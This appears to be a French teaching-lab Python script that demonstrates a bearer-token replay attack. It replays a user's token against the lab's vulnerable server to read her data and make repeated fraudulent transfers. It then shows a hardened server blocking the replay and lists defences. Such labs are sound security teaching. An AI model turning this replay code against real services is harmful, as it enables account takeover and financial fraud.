"""
=============================================================
 LAB ÉDUCATIF - ATTAQUE 2 : TOKEN REPLAY
 VM2 (Kali Linux) - Script d'attaque
=============================================================
 Ce script simule l'attaque complète :
   1. Alice se connecte légitimement
   2. L'attaquant "intercepte" le token (sniffing simulé)
   3. L'attaquant rejoue le token pour accéder aux données
   4. L'attaquant rejoue le token pour faire un virement
   5. Test contre le serveur sécurisé (replay détecté)
 
 Usage : python3 attack_replay.py <IP_VM1>
 Exemple : python3 attack_replay.py 192.168.1.100
=============================================================
"""

import json
import sys
import time
import requests

# ===========================================
#  Configuration
# ===========================================
if len(sys.argv) < 2:
    print("Usage: python3 attack_replay.py <IP_VM1>")
    print("Exemple: python3 attack_replay.py 192.168.1.100")
    sys.exit(1)

TARGET_IP = sys.argv[1]


def separator(title):
    print(f"\n{'='*55}")
    print(f"  {title}")
    print(f"{'='*55}")


def api_call(method, url, token=None, data=None, label=""):
    """Effectue un appel API et affiche le résultat."""
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"

    try:
        if method == "POST":
            r = requests.post(url, headers=headers, json=data, timeout=5)
        else:
            r = requests.get(url, headers=headers, timeout=5)

        print(f"  [{label}] Status: {r.status_code}")
        print(f"  [{label}] Réponse: {json.dumps(r.json(), indent=4, ensure_ascii=False)}")
        return r.status_code, r.json()
    except requests.exceptions.ConnectionError:
        print(f"  ERREUR: Connexion refusée vers {url}")
        return None, None


# ===========================================
#  DÉBUT DE L'ATTAQUE
# ===========================================
print("\n" + "#" * 55)
print("#  ATTAQUE 2 : TOKEN REPLAY")
print("#  Depuis VM2 (Kali) vers VM1 (Ubuntu)")
print("#" * 55)


# -------------------------------------------
#  PHASE A : SERVEUR VULNÉRABLE (port 5002)
# -------------------------------------------
separator("PHASE A : Attaque sur serveur VULNÉRABLE")

# Étape 1 : Alice se connecte
separator("ÉTAPE 1 : Alice se connecte (simulation)")
code, resp = api_call(
    "POST",
    f"http://{TARGET_IP}:5002/login",
    data={"username": "alice"},
    label="Alice"
)

if not resp or "token" not in resp:
    print("\n  ERREUR: Impossible d'obtenir le token.")
    print("  Vérifiez que server_replay_vuln.py est lancé (port 5002)")
    sys.exit(1)

stolen_token = resp["token"]
print(f"\n  [*] Token d'Alice obtenu :")
print(f"      {stolen_token[:60]}...")


# Étape 2 : Alice utilise son token normalement
separator("ÉTAPE 2 : Alice accède à ses données")
api_call(
    "GET",
    f"http://{TARGET_IP}:5002/resource",
    token=stolen_token,
    label="Alice"
)


# Étape 3 : Interception (sniffing simulé)
separator("ÉTAPE 3 : Interception du token (sniffing)")
print("  [!] En conditions réelles, l'attaquant intercepte")
print("      le token via tcpdump/Wireshark sur le réseau.")
print("  [!] Le trafic HTTP est en clair → token visible.")
print(f"\n  [*] Token intercepté :")
print(f"      {stolen_token[:60]}...")
time.sleep(1)


# Étape 4 : L'attaquant rejoue le token
separator("ÉTAPE 4 : REPLAY - L'attaquant utilise le token d'Alice")
code, _ = api_call(
    "GET",
    f"http://{TARGET_IP}:5002/resource",
    token=stolen_token,
    label="Attaquant"
)

if code == 200:
    print("\n  [!] REPLAY RÉUSSI !")
    print("  [!] L'attaquant a accédé aux données d'Alice")


# Étape 5 : L'attaquant rejoue pour un virement
separator("ÉTAPE 5 : REPLAY - Virement frauduleux")
code, _ = api_call(
    "POST",
    f"http://{TARGET_IP}:5002/transfer",
    token=stolen_token,
    data={"amount": 5000},
    label="Attaquant"
)

if code == 200:
    print("\n  [!] VIREMENT REJOUÉ !")
    print("  [!] L'attaquant a effectué un virement avec le token d'Alice")


# Étape 6 : Rejouer ENCORE (prouve l'absence de protection)
separator("ÉTAPE 6 : REPLAY x3 - Prouver l'absence de protection")
for i in range(3):
    print(f"\n  --- Replay #{i+1} ---")
    api_call(
        "POST",
        f"http://{TARGET_IP}:5002/transfer",
        token=stolen_token,
        data={"amount": 1000},
        label=f"Replay#{i+1}"
    )

print("\n  [!] Le même token a été utilisé 3 fois de plus !")
print("  [!] Aucune détection de replay.")


# -------------------------------------------
#  PHASE B : SERVEUR SÉCURISÉ (port 5003)
# -------------------------------------------
separator("PHASE B : Test sur serveur SÉCURISÉ")

# Login sur le serveur sécurisé
separator("ÉTAPE 7 : Login sur serveur sécurisé")
code, resp = api_call(
    "POST",
    f"http://{TARGET_IP}:5003/login",
    data={"username": "alice"},
    label="Alice"
)

if not resp or "token" not in resp:
    print("\n  INFO: Serveur sécurisé non lancé (port 5003)")
    print("  Lancez server_replay_secure.py sur VM1 pour tester")
else:
    secure_token = resp["token"]

    # Première utilisation (légitime)
    separator("ÉTAPE 8 : Première utilisation (légitime)")
    api_call(
        "GET",
        f"http://{TARGET_IP}:5003/resource",
        token=secure_token,
        label="Alice-1er"
    )

    # Tentative de replay
    separator("ÉTAPE 9 : Tentative de REPLAY")
    code, _ = api_call(
        "GET",
        f"http://{TARGET_IP}:5003/resource",
        token=secure_token,
        label="Replay"
    )

    if code == 403:
        print("\n  [+] REPLAY DÉTECTÉ ET BLOQUÉ !")
        print("  [+] Le serveur a reconnu que ce token a déjà été utilisé")

    # Vérifier les stats
    separator("ÉTAPE 10 : Statistiques du serveur sécurisé")
    api_call("GET", f"http://{TARGET_IP}:5003/stats", label="Stats")


# ===========================================
#  RÉSUMÉ FINAL
# ===========================================
separator("RÉSUMÉ DE L'ATTAQUE")
print("""
  SERVEUR VULNÉRABLE (port 5002) :
  ❌ Token valide 24h → fenêtre d'attaque énorme
  ❌ Pas de jti → impossible de tracer les tokens
  ❌ Pas de détection de replay → utilisation illimitée
  ❌ Virements rejouables → pertes financières

  SERVEUR SÉCURISÉ (port 5003) :
  ✅ Token expire en 5 min → fenêtre réduite
  ✅ jti unique par token → traçabilité complète
  ✅ Usage unique → replay détecté et bloqué
  ✅ Virements protégés → pas de double exécution

  RECOMMANDATIONS :
  → Toujours utiliser HTTPS (empêche le sniffing)
  → Tokens à courte durée de vie
  → jti obligatoire + liste de révocation
  → Rate limiting sur les endpoints sensibles
""")
